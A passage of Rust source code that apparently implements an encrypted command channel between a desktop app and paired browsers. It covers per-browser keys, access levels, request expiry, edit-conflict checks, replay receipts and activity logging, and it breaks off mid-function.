//! A paired browser uses the same commands as the desktop renderer. Only
//! explicit local grants reach this channel. Neither device credentials nor
//! limited outline sharing confer workspace access.
pub(super) mod live;
use super::{
    browser, clock, connected, dispatch,
    members::{self, Level},
    origin,
    pace::{self, Channel},
    post, Connector, Result, Scope, Session, Value,
};
use crate::{
    alerts::{self, Alerts, Standing},
    commands::{self, AppState},
};
use base64::{engine::general_purpose::URL_SAFE_NO_PAD as B64, Engine};
use chrono::Utc;
use orchevia_core::connected::{digest, State};
use ring::{
    aead::{Aad, LessSafeKey, Nonce, UnboundKey, AES_256_GCM},
    rand::{SecureRandom, SystemRandom},
};
use serde::Deserialize;
use serde_json::json;
use std::{
    collections::HashMap,
    sync::{Arc, OnceLock},
    time::{Duration, Instant},
};
use tauri::{Emitter, Manager};
use tokio::sync::{mpsc, Mutex};

const LOCKED: &str = "Browser access changed. Check Connected devices.";
const INVALID: &str = "Could not verify the paired message.";
const CONFLICT: &str =
    "Conflict: this item changed on the computer. Review both versions before saving.";
const WAITING: &str = "This browser waits for approval. On the computer, open Settings → General → Connected devices, compare the code and choose what this browser may do.";
const DAY: i64 = 86_400_000;
/// How long the computer keeps a question about access open for an answer.
const PATIENCE: Duration = Duration::from_secs(50);
/// Requests at once from a browser that waits for approval.
const STRANGER: usize = 2;

pub(super) fn grant(data: &State) -> Option<(&str, bool)> {
    if data.paused || data.allowed.is_some_and(|s| !s.workflows || !s.runs) {
        return None;
    }
    if let Some(id) = data
        .account_access
        .as_deref()
        .or(data.workspace_access.as_deref())
        .filter(|_| data.allowed == Some(Scope::ALL))
    {
        return Some((id, true));
    }
    data.input_access.as_deref().map(|id| (id, false))
}

#[derive(Clone, PartialEq)]
pub(super) struct Access {
    device: String,
    browser: String,
    pub(super) grant: String,
    full: bool,
    multi: bool,
    /// What this browser may do with a full grant. Nothing while it waits.
    level: Option<Level>,
    answer: Option<String>,
    secret: Arc<String>,
    token: Arc<String>,
}
impl Access {
    fn current(session: &Session) -> Option<Self> {
        if !session.controls_available {
            return None;
        }
        let data = session.data.as_ref()?;
        let (grant, full) = grant(data)?;
        let multi = data.account_access.as_deref() == Some(grant);
        if multi && (!session.account_browsers || session.roster.as_ref()?.grant != grant) {
            return None;
        }
        Some(Self {
            multi,
            // One browser and one grant, from before each had a level.
            level: (full && !multi).then_some(Level::Full),
            answer: None,
            device: data.device_id.clone(),
            browser: data.browser_id.clone()?,
            grant: grant.into(),
            full,
            secret: session.browser.clone()?,
            token: session.active.clone()?,
        })
    }
    fn channel(&self, session: &Session, recipient: Option<&str>) -> Option<Self> {
        if !self.multi {
            return recipient.is_none().then(|| self.clone());
        }
        let id = recipient?;
        let roster = session.roster.as_ref()?;
        if roster.grant != self.grant {
            return None;
        }
        let (key, answer) = roster.key(id)?;
        Some(Self {
            level: roster.level(id),
            browser: id.into(),
            secret: Arc::new(key.into()),
            answer: Some(answer.into()),
            ..self.clone()
        })
    }
    fn receipt(&self, id: &str) -> Result<String> {
        if self.multi {
            digest(&(&self.grant, &self.browser, id))
        } else {
            digest(&(&self.grant, id))
        }
    }
    pub(super) fn check(&self, session: &Session) -> Result<()> {
        let root = Self::current(session).ok_or(LOCKED)?;
        let expected = if self.answer.is_some() {
            root.channel(session, Some(&self.browser))
        } else {
            Some(root)
        };
        if expected.as_ref() != Some(self) {
            return Err(LOCKED.into());
        }
        Ok(())
    }
    /// Whether this browser still has a channel. Its level may have changed
    /// since the request.
    fn reachable(&self, session: &Session) -> bool {
        let current = Self::current(session)
            .and_then(|root| root.channel(session, self.multi.then_some(self.browser.as_str())));
        current.is_some_and(|now| {
            Self {
                level: self.level,
                ..now
            } == *self
        })
    }
    /// Whether an answer that was prepared for this level may still leave.
    /// A browser without a level only got its standing or a refusal.
    fn may_receive(&self, session: &Session) -> bool {
        self.reachable(session)
            && (self.level.is_none() || !self.multi || {
                let roster = session.roster.as_deref();
                roster.and_then(|r| r.level(&self.browser)) == self.level
            })
    }
    /// How the lists on this computer call the browser.
    fn title(&self, session: &Session) -> String {
        let roster = session.roster.as_deref().filter(|_| self.multi);
        roster.map_or_else(|| "Paired browser".into(), |r| r.title(&self.browser))
    }
    fn cipher(&self, direction: &str, id: &str) -> Result<(LessSafeKey, Aad<String>)> {
        self.cipher_at(
            origin()
                .filter(|s| s.starts_with("https:"))
                .unwrap_or("loopback"),
            direction,
            id,
        )
    }
    fn cipher_at(
        &self,
        host: &str,
        direction: &str,
        id: &str,
    ) -> Result<(LessSafeKey, Aad<String>)> {
        let context = if self.multi {
            format!(
                "workspace-v2.{}.{}.{}.{direction}",
                self.grant,
                self.browser,
                self.answer.as_deref().ok_or(LOCKED)?
            )
        } else {
            format!("workspace-v1.{}.{direction}", self.grant)
        };
        let bytes = browser::derive(&self.secret, &self.device, &context)?;
        let key = UnboundKey::new(&AES_256_GCM, &bytes).map_err(|_| INVALID)?;
        Ok((
            LessSafeKey::new(key),
            Aad::from(format!(
                "{host}.{context}.{}.{}.{id}",
                self.device, self.browser
            )),
        ))
    }
    fn open(&self, message: &Message) -> Result<Request> {
        self.open_at(message, "request")
    }
    fn open_at(&self, message: &Message, direction: &str) -> Result<Request> {
        if !connected::identifier(&message.id) {
            return Err(INVALID.into());
        }
        let (key, aad) = self.cipher(direction, &message.id)?;
        let mut data = B64.decode(&message.ciphertext).map_err(|_| INVALID)?;
        if data.len() < 28 {
            return Err(INVALID.into());
        }
        let (nonce, body) = data.split_at_mut(12);
        let clear = key
            .open_in_place(
                Nonce::try_assume_unique_for_key(nonce).map_err(|_| INVALID)?,
                aad,
                body,
            )
            .map_err(|_| INVALID)?;
        serde_json::from_slice(clear).map_err(|_| INVALID.into())
    }
    fn seal(&self, id: &str, value: &Value, progress: bool) -> Result<Value> {
        self.seal_at(
            id,
            value,
            if progress { "progress" } else { "reply" },
            progress,
        )
    }
    fn seal_at(&self, id: &str, value: &Value, direction: &str, progress: bool) -> Result<Value> {
        let (key, aad) = self.cipher(direction, id)?;
        let mut data = serde_json::to_vec(value).map_err(|_| INVALID)?;
        if data.len() > 29_900_000 {
            data = br#"{"error":"Response exceeds the paired transfer limit."}"#.to_vec();
        }
        let mut nonce = [0; 12];
        SystemRandom::new().fill(&mut nonce).map_err(|_| INVALID)?;
        key.seal_in_place_append_tag(Nonce::assume_unique_for_key(nonce), aad, &mut data)
            .map_err(|_| INVALID)?;
        let mut out = nonce.to_vec();
        out.extend(data);
        let mut reply = json!({"id":id,"box":B64.encode(out),"progress":progress});
        if self.multi {
            reply["recipient"] = json!(self.browser)
        }
        Ok(reply)
    }
}
#[derive(Deserialize)]
struct Message {
    id: String,
    recipient: Option<String>,
    #[serde(rename = "box")]
    ciphertext: String,
}
#[derive(Deserialize)]
struct Mail {
    messages: Vec<Message>,
    #[serde(default)]
    requests: Vec<members::Request>,
}
#[derive(Deserialize)]
#[serde(deny_unknown_fields, rename_all = "camelCase")]
struct Request {
    cmd: String,
    args: Value,
    expires: i64,
    base: Option<Value>,
    after: Option<String>,
}

fn class(cmd: &str) -> Result<&'static str> {
    static MANIFEST: OnceLock<HashMap<String, String>> = OnceLock::new();
    MANIFEST
        .get_or_init(|| {
            serde_json::from_str(include_str!("../../../src/lib/paired-commands.json"))
                .unwrap_or_default()
        })
        .get(cmd)
        .map(String::as_str)
        .filter(|s| *s != "local")
        .ok_or_else(|| "This action requires the desktop app.".into())
}
fn authorize(access: &Access, request: &Request, now: i64) -> Result<&'static str> {
    let kind = class(&request.cmd)?;
    if !request.args.is_object() {
        return Err(INVALID.into());
    }
    if !access.full && kind != "limited" {
        return Err(LOCKED.into());
    }
    if access.full && request.cmd != "browser_access" {
        let level = access.level.ok_or(WAITING)?;
        if !level.allows(&request.cmd) {
            return Err(format!(
                "This browser is set to “{}”, which does not include this. Change it in Connected devices on the computer.",
                level.label()
            ));
        }
    }
    let ttl = match kind {
        "read" | "live" | "limited" => 90_000,
        _ => 7 * DAY,
    };
    let valid = |now: i64| request.expires > now && request.expires <= now + ttl + 30_000;
    if valid(now) {
        return Ok(kind);
    }
    let ahead = clock::ahead();
    Err(if ahead != 0 && valid(now - ahead) {
        format!("The clock on the paired computer is {}. Turn on automatic date and time there, then try again.", clock::describe(ahead))
    } else if request.expires > now - ahead {
        "The clock on this device is ahead of the paired computer. Turn on automatic date and time here, then try again.".into()
    } else {
        "Expired. Refresh before trying again. If this keeps happening, check the date and time on both devices.".into()
    })
}

// Compare only the edited record. Two pending edits to unrelated workflows
// (or a scheduler tick while editing a schedule) must not invalidate each other.
fn revision(kind: &str, value: &Value) -> Result<Value> {
    versions(kind, value, by_itself(kind))
}
/// What the computer changes in a record without a person. A memory has its own
/// check for a summary that changed meanwhile (`summaryBase`).
fn by_itself(kind: &str) -> &'static [&'static str] {
    match kind {
        "list_schedules" | "list_watchers" => &[
            "lastRunAt",
            "nextRunAt",
            "lastStatus",
            "deferredSlot",
            "lastHeadSha",
            "lastCheckedAt",
            "lastResult",
            "more",
        ],
        "list_memories" => &[
            "entryCount",
            "lastEntryAt",
            "summary",
            "lastCompactionError",
            "updatedAt",
        ],
        _ => &[],
    }
}
/// The same as 1.3.0 and older made it. A browser can still have that one, also
/// with a change that waited here until after the update.
fn revision_before(kind: &str, value: &Value) -> Result<Value> {
    match kind {
        "list_examples" => Ok(json!(digest(value)?)),
        "list_memories" => versions(kind, value, &[]),
        "list_watchers" => versions(kind, value, &by_itself(kind)[..7]),
        _ => revision(kind, value),
    }
}
/// Every version that a browser can have of what is saved now.
fn seen_as(kind: &str, value: &Value) -> Result<Vec<Value>> {
    let mut all = vec![revision(kind, value)?, revision_before(kind, value)?];
    if kind == "list_watchers" {
        // The first check unticks "start with the newest one". From then on a
        // form cannot tick it again (`Watcher::prepare_save`), so a browser
        // that did not hear of it loses nothing. Without that check, only a
        // person can have unticked it.
        let mut before = value.clone();
        for row in before.as_array_mut().into_iter().flatten() {
            if row["enabled"] == true && row["lastCheckedAt"].is_string() {
                row["startWithNewest"] = json!(true);
            }
        }
        all.push(revision(kind, &before)?);
        all.push(revision_before(kind, &before)?);
    }
    Ok(all)
}
fn versions(kind: &str, value: &Value, by_itself: &[&str]) -> Result<Value> {
    let list = match kind {
        "list_templates" => value["user"].as_array(),
        "list_workflows"
        | "list_agent_profiles"
        | "list_mcp_servers"
        | "list_watchers"
        | "list_schedules"
        | "list_memories"
        | "list_examples"
        | "list_preferences" => value.as_array(),
        _ => None,
    };
    let Some(list) = list else {
        // Runs that start meanwhile are no change of what is saved.
        if kind == "other_ais" {
            let mut saved = value.clone();
            if let Some(all) = saved.as_object_mut() {
                all.remove("today");
            }
            return Ok(json!(digest(&saved)?));
        }
        return Ok(json!(digest(value)?));
    };
    let mut items = serde_json::Map::new();
    for item in list {
        let Some(id) = item["id"].as_str().or_else(|| item["key"].as_str()) else {
            continue;
        };
        let mut entry = item.clone();
        if let Some(row) = entry.as_object_mut() {
            row.retain(|key, _| !by_itself.contains(&key.as_str()));
        }
        items.insert(id.to_owned(), json!(digest(&entry)?));
    }
    Ok(Value::Object(items))
}
fn target(args: &Value) -> Option<&str> {
    [
        "workflow",
        "profile",
        "server",
        "watcher",
        "schedule",
        "memory",
        "preference",
        "template",
        "example",
    ]
    .iter()
    .find_map(|field| {
        let item = &args[*field];
        item["id"].as_str().or_else(|| item["key"].as_str())
    })
    .or_else(|| args["id"].as_str())
    .or_else(|| args["key"].as_str())
    .or_else(|| args["memoryId"].as_str())
}

fn edit_stamp(kind: &str, args: &Value, revision: &Value) -> Result<String> {
    let id = target(args);
    let record = if revision.is_object() {
        id.map_or(revision, |k| &revision[k])
    } else {
        revision
    };
    digest(&(kind, id, &args["adapter"], record))
}

fn matches_base(kind: &str, current: &Value, args: &Value, base: Option<&Value>) -> Result<bool> {
    let Some(base) = base else { return Ok(false) };
    let same = |current: &Value| match target(args) {
        Some(id) if current.is_object() && base.is_object() => current.get(id) == base.get(id),
        _ => base == current,
    };
    Ok(seen_as(kind, current)?.iter().any(same))
}
/// Whether this is still what an earlier edit of the same browser left. That
/// edit can be from before an update of this app.
fn follows(
    db: &orchevia_core::db::SqliteDb,
    earlier: &str,
    (kind, args): (&str, &Value),
    current: &Value,
) -> Result<bool> {
    for seen in seen_as(kind, current)? {
        let stamp = edit_stamp(kind, args, &seen)?;
        if db
            .browser_edit_matches(earlier, &stamp)
            .map_err(|_| CONFLICT)?
        {
            return Ok(true);
        }
    }
    Ok(false)
}
/// Only values that the workflow asks for. The kind of event comes along when a run
/// is repeated, and only adds care: its texts count as ones of somebody else.
fn only_known(
    workflow: &orchevia_core::workflow::Workflow,
    inputs: &HashMap<String, String>,
) -> Result<()> {
    let known =
        |name: &String| name == "watcherKind" || workflow.inputs.iter().any(|i| &i.name == name);
    if inputs.keys().all(known) {
        Ok(())
    } else {
        Err("Unknown workflow input.".into())
    }
}
/// Examples are listed for one workflow. A change names only the example, so the
/// list to compare with is the one of its workflow. An example never moves to
/// another one, so a change that says so was made for something else.
fn about_its_workflow(db: &orchevia_core::db::SqliteDb, cmd: &str, args: &mut Value) -> Result<()> {
    let own = |id: &str| db.workflow_of_example(id).map_err(|_| CONFLICT);
    let workflow = if cmd == "delete_example" {
        own(args["id"].as_str().ok_or(INVALID)?)?.ok_or(CONFLICT)?
    } else {
        let example = &args["example"];
        let given = example["workflowId"].as_str().ok_or(INVALID)?;
        let known = example["id"].as_str().map(own).transpose()?.flatten();
        if known.is_some_and(|own| own != given) {
            return Err(CONFLICT.into());
        }
        given.to_owned()
    };
    args["workflowId"] = json!(workflow);
    Ok(())
}
/// The workflow that a schedule starts.
fn scheduled(db: &orchevia_core::db::SqliteDb, args: &Value) -> Result<String> {
    let id = args["id"].as_str().ok_or(INVALID)?;
    let schedule = db.get_schedule(id).map_err(|_| CONFLICT)?;
    Ok(schedule.ok_or(CONFLICT)?.workflow_id)
}
/// Whether a failed run goes on with another version of its workflow.
fn goes_on_changed(cmd: &str, args: &Value) -> bool {
    cmd == "go_on_with_run" && args["changed"] != false
}
fn failed_run(
    db: &orchevia_core::db::SqliteDb,
    args: &Value,
) -> Result<orchevia_core::db::StoredRun> {
    let id = args["runId"].as_str().ok_or(INVALID)?;
    let run = db.get_run(id).map_err(|_| CONFLICT)?;
    run.ok_or_else(|| CONFLICT.into())
}
/// A value that the run was given and that the saved workflow does not ask for
/// any more. Nobody can tell what a step does with it.
fn no_longer_asked(
    run: &orchevia_core::db::StoredRun,
    then: Option<&orchevia_core::workflow::Workflow>,
    now: &orchevia_core::workflow::Workflow,
) -> Result<()> {
    let asks = |workflow: &orchevia_core::workflow::Workflow, name: &str| {
        workflow.inputs.iter().any(|input| input.name == name)
    };
    let gone = run
        .inputs
        .keys()
        .find(|name| then.map_or(true, |then| asks(then, name)) && !asks(now, name));
    match gone {
        Some(name) => Err(format!(
            "The workflow does not ask for '{name}' any more, and this run was started with it. Go on from the computer instead."
        )),
        None => Ok(()),
    }
}
/// Values that a browser without Full control may not give a step.
fn check_inputs(
    app: &tauri::AppHandle,
    db: &orchevia_core::db::SqliteDb,
    workflow: &orchevia_core::workflow::Workflow,
    inputs: &HashMap<String, String>,
) -> Result<()> {
    let home = app
        .path()
        .home_dir()
        .map_err(|_| "Home folder unavailable.")?;
    let root = orchevia_core::workspace::root(db);
    let below = orchevia_core::nested::below(db, workflow);
    orchevia_core::browser_inputs::check(
        orchevia_core::browser_inputs::Who::Browser,
        workflow,
        &below,
        inputs,
        &home,
        root.as_deref(),
    )
}
/// Words of a browser without Full control in place of the answer of a step.
/// The answer as it stands was made on this computer.
fn check_words(db: &orchevia_core::db::SqliteDb, args: &Value) -> Result<()> {
    let run = failed_run(db, args)?;
    let step = args["nodeId"].as_str().ok_or(INVALID)?;
    let words = args["words"].as_str().ok_or(INVALID)?;
    let rows = db.list_node_results(&run.id).map_err(|_| CONFLICT)?;
    let answer = rows.iter().rev().find(|row| row.node_id == step);
    if answer.is_some_and(|row| row.stdout.trim() == words.trim()) {
        return Ok(());
    }
    let workflow = db.get_run_snapshot(&run.id).map_err(|_| CONFLICT)?;
    let workflow = workflow.ok_or(CONFLICT)?;
    let below = db.run_tree(&run.id).map_err(|_| CONFLICT)?;
    orchevia_core::browser_inputs::check_words(&workflow, &below, step, words)
}
/// A yes of a browser without Full control, with its note and its changes. Then
/// it is only for the approval that was checked here.
fn check_decision(db: &orchevia_core::db::SqliteDb, args: &mut Value) -> Result<()> {
    let run = args["runId"].as_str().ok_or(INVALID)?;
    let asked = db.pending_approval_id(run).map_err(|_| CONFLICT)?;
    let rows = db.list_node_results(run).map_err(|_| CONFLICT)?;
    let asked = rows.into_iter().find(|row| Some(row.id) == asked);
    // Decided meanwhile. The command says so.
    let Some(asked) = asked else { return Ok(()) };
    let workflow = db.get_run_workflow(run).map_err(|_| CONFLICT)?;
    let workflow = workflow.ok_or(CONFLICT)?;
    let below = db.run_tree(run).map_err(|_| CONFLICT)?;
    let note = args["note"].as_str().unwrap_or("");
    let reviewed: Option<orchevia_core::exact::Reviewed> =
        serde_json::from_value(args["reviewed"].clone()).map_err(|_| INVALID)?;
    let edits = reviewed.map_or_else(Vec::new, |reviewed| reviewed.edits);
    orchevia_core::browser_inputs::check_decision(&workflow, &below, &asked, note, &edits)?;
    if args["expectedApprovalId"].is_null() {
        args["expectedApprovalId"] = json!(asked.id);
    }
    Ok(())
}
/// Arguments can hold a key that someone pasted there. Only a browser that
/// may edit them needs to see them. Of the files in a conversation every browser
/// gets only what it shows: the address at the service can open without a key,
/// and the path is about this computer.
fn trimmed(access: &Access, cmd: &str, mut value: Value) -> Value {
    if cmd == "open_chat" {
        // `get_mut`, because an index would add what is missing.
        let messages = value.get_mut("messages").and_then(Value::as_array_mut);
        for file in messages
            .into_iter()
            .flatten()
            .filter_map(|message| message.get_mut("files")?.as_array_mut())
            .flatten()
            .filter_map(Value::as_object_mut)
        {
            file.retain(|key, _| ["name", "kind", "size"].contains(&key.as_str()));
        }
        return value;
    }
    let field = match cmd {
        "list_agent_profiles" => "extraArgs",
        "list_mcp_servers" => "args",
        _ => return value,
    };
    if access.level != Some(Level::Full) {
        for item in value.as_array_mut().into_iter().flatten() {
            item[field] = json!([]);
        }
    }
    value
}
/// What a browser may do now. A browser that waits can keep the question open
/// until the person decided, so that it does not have to ask all the time.
async fn standing(
    connector: &Connector,
    db: &orchevia_core::db::SqliteDb,
    access: &Access,
    args: &Value,
    patience: Duration,
) -> Result<Value> {
    if !access.multi {
        return Ok(json!({"value":{
            "level": access.level,
            "taskSections": true,
            "expandedCatalog": true,
            "messages": true,
        }}));
    }
    let until = Instant::now() + patience;
    let _ = db.note_browser_seen(&access.browser, Utc::now().timestamp_millis());
    // Someone may be answering a prompt while access changes. The name can wait.
    if let (Some(name), Ok(_lock)) = (args["name"].as_str(), connector.enrollment.try_lock()) {
        let mut session = connector.inner.lock().await;
        if !access.reachable(&session) {
            return Err(LOCKED.into());
        }
        let mut roster = session.roster.as_deref().ok_or(LOCKED)?.clone();
        if roster.rename(&access.browser, name) {
            // Not worth a prompt of the credential store: the next change of
            // access saves it too.
            session.roster = Some(Arc::new(roster));
        }
    }
    loop {
        {
            let session = connector.inner.lock().await;
            if !access.reachable(&session) {
                return Err(LOCKED.into());
            }
            let roster = session.roster.as_deref().ok_or(LOCKED)?;
            let level = roster.level(&access.browser);
            if level.is_some() || args["wait"] != true || Instant::now() >= until {
                return Ok(json!({"value":{
                    "level": level,
                    "taskSections": true,
                    "expandedCatalog": true,
                    "messages": true,
                    "code": roster.code(&access.browser, &access.device),
                }}));
            }
        }
        tokio::time::sleep(Duration::from_millis(500)).await;
    }
}
/// Commands that only read, also when they fail, or that keep the interface in
/// step. They are not worth listing.
fn routine(cmd: &str, args: &Value) -> bool {
    class(cmd) == Ok("read")
        || matches!(
            cmd,
            "run_form"
                | "mark_notification_read"
                | "mark_all_notifications_read"
                | "record_update_notice"
                | "observe_edits"
                | "chat_seen"
                | "cancel_mcp_check"
        )
        || (cmd == "set_setting" && args["key"].as_str().is_some_and(|k| k.starts_with("ui.")))
}
/// The name of the item that a command is about. Never its content. A name in
/// the request counts only for a command that saves it; for the others it could
/// be any name, so the stored one is shown.
fn subject(db: &orchevia_core::db::SqliteDb, cmd: &str, args: &Value) -> String {
    let named = [
        "workflow", "profile", "server", "watcher", "schedule", "memory", "template",
    ];
    let saves = ["save_", "import_"]
        .iter()
        .any(|verb| cmd.starts_with(verb));
    if let Some(name) = named
        .iter()
        .filter(|_| saves)
        .find_map(|k| args[*k]["name"].as_str())
    {
        return name.into();
    }
    let workflow = |id: &str| {
        let found = db.get_workflow(id).ok().flatten();
        found.map(|w| w.name)
    };
    let run = args["runId"].as_str();
    run.and_then(|id| db.get_run(id).ok().flatten())
        .and_then(|run| workflow(&run.workflow_id))
        .or_else(|| args["workflowId"].as_str().and_then(workflow))
        .or_else(|| args["id"].as_str().and_then(workflow))
        .or_else(|| {
            let schedule = db.get_schedule(args["id"].as_str()?).ok().flatten()?;
            Some(schedule.name)
        })
        .or_else(|| args["name"].as_str().filter(|_| saves).map(Into::into))
        .or_else(|| args["key"].as_str().map(Into::into))
        .unwrap_or_default()
}
/// The files that a step named as a result. A browser that may only look gets
/// these; what else changed in the folders meanwhile can be somebody's own.
async fn named_result(app: &tauri::AppHandle, args: &Value) -> Result<()> {
    let run = args["runId"].as_str().ok_or(INVALID)?.to_owned();
    let path = args["path"].as_str().ok_or(INVALID)?.to_owned();
    let db = Arc::clone(&app.state::<AppState>().db);
    let listed = tokio::task::spawn_blocking(move || {
        orchevia_core::outputs::list_run_files(&db, &run)
            .map(|found| found.files.iter().any(|file| file.path == path))
    });
    if listed.await.map_err(|e| e.to_string())?? {
        return Ok(());
    }
    Err(
        "This browser is set to “View only”. It can open the files that a step named as a result."
            .into(),
    )
}
/// The evidence of a run without the files that only changed meanwhile, by the
/// same rule.
async fn named_evidence(app: &tauri::AppHandle, found: Value) -> Result<Value> {
    let db = Arc::clone(&app.state::<AppState>().db);
    let found: orchevia_core::evidence::Evidence =
        serde_json::from_value(found).map_err(|e| e.to_string())?;
    let named = tokio::task::spawn_blocking(move || found.only_named(&db));
    let named = named.await.map_err(|e| e.to_string())??;
    serde_json::to_value(named).map_err(|e| e.to_string())
}
const UNKNOWN_OUTCOME: &str = "Outcome unknown. Check the computer before trying again.";

/// A refused change stays refused, also when the same message comes again after
/// the browser got more access. When it came before, it may have been carried
/// out while the browser had more access, and only its answer was lost.
fn refuse(
    db: &orchevia_core::db::SqliteDb,
    access: &Access,
    id: &str,
    request: &Request,
    why: String,
) -> String {
    let now = Utc::now().timestamp_millis();
    if class(&request.cmd).is_ok_and(|kind| kind != "read") {
        if let Ok(receipt) = access.receipt(id) {
            let until = request.expires.clamp(now, now + 8 * DAY);
            if let Ok(false) = db.claim_browser_request(&receipt, until, now) {
                return UNKNOWN_OUTCOME.into();
            }
        }
    }
    why
}
/// Take the result of a request. One whose browser got another level in the
/// meantime has no answer, so its message is free to come again.
fn take_answer(
    item: Value,
    replies: &mut Vec<Value>,
    active: &mut HashMap<String, (String, Option<Level>)>,
) {
    match item["forget"].as_str() {
        Some(id) => {
            active.remove(id);
        }
        None => replies.push(item),
    }
}
fn empty_channel() -> tauri::ipc::Channel<&'static str> {
    tauri::ipc::Channel::new(|_| Ok(()))
}

async fn execute(
    app: &tauri::AppHandle,
    access: &Access,
    message: &Message,
    writes: &Mutex<()>,
    progress: tauri::ipc::Channel<&'static str>,
) -> Result<Value> {
    let state = app.state::<AppState>();
    access.check(&*state.connector.inner.lock().await)?;
    let request = access.open(message)?;
    let mut kind = authorize(access, &request, Utc::now().timestamp_millis());
    if request.cmd == "browser_access" {
        kind?;
        let (connector, args) = (&state.connector, &request.args);
        return standing(connector, &state.db, access, args, PATIENCE).await;
    }
    if let Err(why) = kind {
        kind = Err(refuse(&state.db, access, &message.id, &request, why));
    }
    // A name that is no command comes from no page of ours.
    let unknown = kind.is_err() && class(&request.cmd).is_err();
    if unknown || routine(&request.cmd, &request.args) || access.level.is_none() && access.full {
        let name = access.title(&*state.connector.inner.lock().await);
        let work = perform(app, access, message, request, kind?, writes, progress);
        return orchevia_core::decided_from::browser(name, work).await;
    }
    // Read the name first: the command may delete the item.
    let (cmd, detail) = (
        request.cmd.clone(),
        subject(&state.db, &request.cmd, &request.args),
    );
    let name = {
        let session = state.connector.inner.lock().await;
        access.title(&session)
    };
    let result = match kind {
        // A decision keeps the browser that it came from.
        Ok(kind) => {
            let work = perform(app, access, message, request, kind, writes, progress);
            orchevia_core::decided_from::browser(name.clone(), work).await
        }
        Err(error) => Err(error),
    };
    let now = Utc::now().timestamp_millis();
    let _ =
        state
            .db
            .log_browser_activity(now, (&access.browser, &name), &cmd, &detail, result.is_ok());
    result
}

async fn perform(
    app: &tauri::AppHandle,
    access: &Access,
    message: &Message,
    mut request: Request,
    kind: &'static str,
    writes: &Mutex<()>,
    progress: tauri::ipc::Channel<&'static str>,
) -> Result<Value> {
    let state = app.state::<AppState>();
    let cmd = request.cmd.as_str();
    let edited = !matches!(kind, "read" | "live" | "limited");
    let _writer = if edited {
        Some(writes.lock().await)
    } else {
        None
    };
    let read = cmd == "run_form" || kind == "read";
    if kind == "list_examples" {
        about_its_workflow(&state.db, cmd, &mut request.args)?;
    }
    if cmd == "run_workflow" {
        let workflow = request.args["workflowId"].as_str().ok_or(INVALID)?;
        state
            .connector
            .before_remote_start(&state.db, workflow)
            .await?;
    } else if goes_on_changed(cmd, &request.args) {
        // Another version of the workflow, so this is like a new start.
        let workflow = failed_run(&state.db, &request.args)?.workflow_id;
        state
            .connector
            .before_remote_start(&state.db, &workflow)
            .await?;
    } else if cmd == "fire_schedule_now" {
        let workflow = scheduled(&state.db, &request.args)?;
        state
            .connector
            .before_remote_start(&state.db, &workflow)
            .await?;
        // Another device may still change the schedule. Start only this one.
        request.args["workflowId"] = json!(workflow);
    } else if cmd == "start_form" {
        let workflow = {
            let session = state.connector.inner.lock().await;
            access.check(&session)?;
            session.controls.as_ref().ok_or(LOCKED)?.form(
                &state.db,
                session.data.as_ref().ok_or(LOCKED)?,
                &request.args,
                Utc::now().timestamp_millis(),
            )?
        };
        state
            .connector
            .before_remote_start(&state.db, &workflow.id)
            .await?;
    }
    let mut session = state.connector.inner.lock().await;
    let now = Utc::now().timestamp_millis();
    access.check(&session)?;
    authorize(access, &request, now)?;
    let args = &mut request.args;
    let receipt = access.receipt(&message.id)?;
    if !read
        && !state
            .db
            .claim_browser_request(
                &receipt,
                if edited {
                    request.expires.max(now + 8 * DAY)
                } else {
                    request.expires
                },
                now,
            )
            .map_err(|_| "Cannot record browser request.")?
    {
        return Err(UNKNOWN_OUTCOME.into());
    }
    if cmd == "start_form" || cmd == "run_form" || cmd == "run_workflow" {
        let w = if cmd == "run_workflow" {
            let id = args["workflowId"].as_str().ok_or(INVALID)?;
            let stored = state
                .db
                .get_workflow(id)
                .map_err(|_| CONFLICT)?
                .ok_or(CONFLICT)?;
            if args["updatedAt"] != json!(stored.updated_at) {
                return Err(CONFLICT.into());
            }
            stored.definition
        } else {
            let data = session.data.clone().ok_or(LOCKED)?;
            let controls = session.controls.as_mut().ok_or(LOCKED)?;
            controls.form(&state.db, &data, args, now)?
        };
        if cmd == "run_form" {
            // The limited grant shares the form, never prompts or commands.
            let nodes: Vec<_> = w
                .nodes
                .iter()
                .map(|n| json!({"id":n.id,"type":n.kind,"config":{}}))
                .collect();
            return Ok(
                json!({"value":{"name":w.name,"id":args["target"],"schemaVersion":w.schema_version,"inputs":w.inputs,"limits":w.limits,"defaults":{"memory":w.defaults.and_then(|d|d.memory)},"nodes":nodes,"edges":[]}}),
            );
        }
        let inputs =
            serde_json::from_value::<Option<HashMap<String, String>>>(args["inputs"].clone())
                .map_err(|_| INVALID)?
                .unwrap_or_default();
        only_known(&w, &inputs)?;
        let options = serde_json::from_value::<Option<orchevia_core::run_controls::RunOptions>>(
            args["options"].clone(),
        )
        .map_err(|_| "Invalid run options.")?
        .unwrap_or_default();
        // Limited sharing has no levels: there the person chose the workflows
        // that take inputs from the browser.
        if access.level.is_some_and(|level| level != Level::Full) && !options.dry_run {
            check_inputs(app, &state.db, &w, &inputs)?;
        }
        let rehearsed = args["rehearsed"].as_str();
        let started = commands::start_saved(&state, w, inputs, options, rehearsed)?;
        if cmd == "start_form" {
            if let Some(c) = session.controls.as_mut() {
                c.invalidate(now)
            }
        }
        return Ok(json!({"value":started}));
    }
    if goes_on_changed(cmd, args) {
        let run = failed_run(&state.db, args)?;
        let stored = state
            .db
            .get_workflow(&run.workflow_id)
            .map_err(|_| CONFLICT)?
            .ok_or(CONFLICT)?;
        // Exactly the version that is checked here goes on.
        if args["updatedAt"] != json!(stored.updated_at) {
            return Err(CONFLICT.into());
        }
        if access.level != Some(Level::Full) {
            let then = state.db.get_run_workflow(&run.id).map_err(|_| CONFLICT)?;
            no_longer_asked(&run, then.as_ref(), &stored.definition)?;
            check_inputs(app, &state.db, &stored.definition, &run.inputs)?;
        }
    }
    if cmd == "go_on_with_words" && access.level != Some(Level::Full) {
        check_words(&state.db, args)?;
    }
    if cmd == "approve_run" && args["approved"] == true && access.level != Some(Level::Full) {
        check_decision(&state.db, args)?;
    }
    if cmd == "give_assistant_task" && access.level != Some(Level::Full) {
        let home = (app.path().home_dir()).map_err(|_| "Home folder unavailable.")?;
        let root = orchevia_core::workspace::root(&state.db);
        for file in args["files"].as_array().into_iter().flatten() {
            let file = std::path::Path::new(file.as_str().ok_or(INVALID)?);
            orchevia_core::browser_inputs::visible(&home, root.as_deref(), file)?;
        }
    }
    drop(session);
    if edited {
        let current = dispatch::dispatch(app, kind, args, empty_channel()).await?;
        if let Some(after) = &request.after {
            let previous = access.receipt(after)?;
